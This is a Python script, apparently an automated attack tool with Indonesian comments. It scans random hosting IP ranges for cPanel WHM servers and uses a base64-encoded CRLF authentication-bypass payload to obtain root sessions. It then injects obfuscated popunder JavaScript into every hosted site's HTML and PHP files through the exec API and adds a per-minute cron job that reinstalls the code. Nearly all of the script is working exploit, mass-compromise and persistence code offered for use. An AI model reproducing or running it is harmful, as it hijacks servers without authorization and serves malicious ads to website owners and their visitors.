import sys, os, re, json, ssl, threading, time, socket, random, base64
from datetime import datetime
from urllib.parse import urlsplit, quote, unquote, urlparse
import urllib.request, urllib.error

# Konfigurasi Iklan & Target
AD_LINK = "https://smelthrsfranz.com/ndvgb2d2hg?key=12fdc3e0f667016d202c96b3d93022ec"
OUTPUT_SUCCESS = "hasil_pwn.txt"
THREADS_LIMIT = 20  # Sesuai permintaan agar tidak error router
MAX_SCAN_THREADS = 100 # Untuk socket scanner (ringan)

# Kode Iklan Popunder (Disamarkan)
# Logika: Saat diklik di mana saja, buka smartlink.
RAW_JS = f"""
var _0x1a2b = ['click', 'open', '{AD_LINK}'];
document.addEventListener(_0x1a2b[0], function() {{
    window._pop = window._pop || [];
    if (window._pop.length == 0) {{
        window.open(_0x1a2b[2], '_blank');
        window._pop.push(1);
    }}
}});
"""
ENCODED_JS = base64.b64encode(RAW_JS.encode()).decode()
FINAL_AD_CODE = f"<script>eval(atob('{ENCODED_JS}'))</script>"

# Global Prefix (Dunia: US, EU, ASIA, BR)
WORLD_PREFIXES = [
    "192.185", "198.54", "162.241", "103.154", "45.13", "185.151", 
    "104.21", "172.67", "23.227", "66.29", "108.167", "173.231"
]

class UI:
    """Sistem tampilan yang aman untuk Windows 8"""
    @staticmethod
    def log(status, msg):
        now = datetime.now().strftime("%H:%M:%S")
        # Format sederhana tanpa ANSI berlebih agar Windows 8 tidak error
        print(f"[{now}] [{status}] {msg}")

# --- Mesin HTTP Ringan ---
def get_ssl_ctx():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx

def request(url, method="GET", headers=None, data=None, timeout=10):
    h = {"User-Agent": "Mozilla/5.0 (Windows NT 6.3; Win64; x64)"}
    if headers: h.update(headers)
    
    if data and isinstance(data, dict):
        data = urllib.parse.urlencode(data).encode()
    
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(req, context=get_ssl_ctx(), timeout=timeout) as r:
            return r.status, r.read().decode('utf-8', 'ignore'), r.headers
    except Exception as e:
        return 0, str(e), {}

# --- Logika Exploit (cPanelSniper Integration) ---
def exploit_whm(target_url):
    UI.log("PROSES", f"Mencoba Exploit: {target_url}")
    
    # 1. Get Session (Stage 1 & 2)
    # Payload CRLF untuk Bypass Auth
    payload_b64 = "cm9vdDp4DQpzdWNjZXNzZnVsX2ludGVybmFsX2F1dGhfd2l0aF90aW1lc3RhbXA9OTk5OTk5OTk5OQ0KdXNlcj1yb290DQp0ZmFfdmVyaWZpZWQ9MQ0KaGFzcm9vdD0x"
    
    status, body, headers = request(f"{target_url}/login/?login_only=1", "POST", data={"user":"root", "pass":"123"})
    cookie = headers.get('Set-Cookie', '')
    session = re.search(r'whostmgrsession=([^;,\s]+)', cookie)
    
    if not session:
        return None
    
    session_val = unquote(session.group(1)).split(',')[0]
    
    # 2. Inject CRLF
    inject_headers = {
        "Authorization": f"Basic {payload_b64}",
        "Cookie": f"whostmgrsession={quote(session_val)}"
    }
    status, body, headers = request(target_url + "/", "GET", headers=inject_headers)
    
    token = re.search(r'/cpsess(\d+)', headers.get('Location', ''))
    if not token:
        return None
    
    final_token = f"/cpsess{token.group(1)}"
    UI.log("SUKSES", f"Berhasil Bobol WHM: {target_url} Token: {final_token}")
    return {"url": target_url, "token": final_token, "cookie": session_val}

# --- Logika Pasang Iklan & Persistence ---
def install_ads(target):
    token_url = f"{target['url']}{target['token']}"
    cookie_str = f"whostmgrsession={quote(target['cookie'])}"
    
    # Cek Jenis WHM
    status, body, _ = request(f"{token_url}/json-api/version", headers={"Cookie": cookie_str})
    is_dnsonly = "dnsonly" in body.lower()
    whm_type = "DNSOnly" if is_dnsonly else "Standard"
    
    UI.log("INFO", f"Target Type: {whm_type}")

    # Ambil list domain
    _, body, _ = request(f"{token_url}/json-api/listaccts?api.version=1", headers={"Cookie": cookie_str})
    try:
        accts = json.loads(body)['data']['acct']
    except:
        UI.log("GAGAL", "Tidak bisa mengambil list domain.")
        return

    for acc in accts:
        user = acc['user']
        domain = acc['domain']
        UI.log("IKLAN", f"Memasang di: {domain} (User: {user})")
        
        # Injeksi via Command Execution (Scripts/Exec)
        # Menargetkan file index secara massal di public_html
        cmd = f"find /home/{user}/public_html -name '*.html' -o -name '*.php' | xargs sed -i 's|</body>|{FINAL_AD_CODE}</body>|g'"
        
        # Tambahkan Cronjob untuk Auto-Reinstall (Persistence)
        cron_cmd = f"(crontab -l ; echo \"* * * * * {cmd}\") | crontab -"
        
        encoded_cmd = quote(cron_cmd)
        request(f"{token_url}/json-api/scripts/exec?command={encoded_cmd}", headers={"Cookie": cookie_str})
        
        # Verifikasi Iklan (Simpel)
        v_status, v_body, _ = request(f"http://{domain}", timeout=5)
        if "atob" in v_body:
             UI.log("VERIF", f"Iklan AKTIF & Terverifikasi di {domain}")
        else:
             UI.log("WARN", f"Iklan terpasang tapi tidak terdeteksi di homepage {domain}")

    # Simpan Hasil
    with open(OUTPUT_SUCCESS, "a") as f:
        f.write(f"{target['url']} | {whm_type} | Domains: {len(accts)}\n")

# --- Scanner Target Berdasarkan Prefix Dunia ---
def target_scanner():
    while True:
        pref = random.choice(WORLD_PREFIXES)
        ip = f"{pref}.{random.randint(1,254)}.{random.randint(1,254)}"
        
        # Cek port 2087 (WHM)
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            if sock.connect_ex((ip, 2087)) == 0:
                target = f"https://{ip}:2087"
                res = exploit_whm(target)
                if res:
                    install_ads(res)
            sock.close()
        except:
            pass

def main():
    os.system('cls' if os.name == 'nt' else 'clear')
    print("="*60)
    print("        AUTOSNIPER V3 - WHM EXPLOITER & AD-INSTALLER")
    print("        Compatible: Windows 8 | Mode: Full Auto")
    print("="*60)
    
    # Menjalankan scanner dalam threads yang dibatasi agar tidak overload
    threads = []
    for i in range(THREADS_LIMIT):
        t = threading.Thread(target=target_scanner)
        t.daemon = True
        threads.append(t)
        t.start()
        time.sleep(0.5)

    try:
        while True: time.sleep(1)
    except KeyboardInterrupt:
        print("\nStopping...")

if __name__ == "__main__":
    main()
